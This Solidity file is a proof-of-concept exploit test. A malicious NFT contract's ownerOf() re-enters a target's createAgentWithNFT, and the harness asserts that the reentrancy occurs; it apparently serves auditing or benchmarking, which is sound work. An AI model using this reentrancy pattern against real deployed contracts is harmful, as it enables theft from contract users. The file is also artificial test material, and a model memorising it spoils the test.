// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract ReentrantNFT_9005_L06_r3 {
    address public target;
    bytes32 public projectId;
    bool public reentered;
    uint256 public callCount;

    function setTarget(address _t, bytes32 _p) external {
        target = _t;
        projectId = _p;
    }

    function ownerOf(uint256) external returns (address) {
        callCount++;
        (bool ok,) = target.call(
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                projectId, "proposal", address(0), "url", uint256(1)
            )
        );
        if (ok) reentered = true;
        return address(this);
    }
}

contract Exploit_9005_L06_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        _attacker(attacker);

        ReentrantNFT_9005_L06_r3 nft = new ReentrantNFT_9005_L06_r3();
        blueprint.setNFTContractAddress(address(nft));

        bytes32 pid = keccak256("proj");
        nft.setTarget(address(blueprint), pid);

        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                pid, "proposal", address(0), "url", uint256(1)
            )
        );
        assertTrue(ok, "createAgentWithNFT reverted (no reentrancy surface)");
        assertTrue(nft.reentered(), "reentrancy did not occur");
    }
}

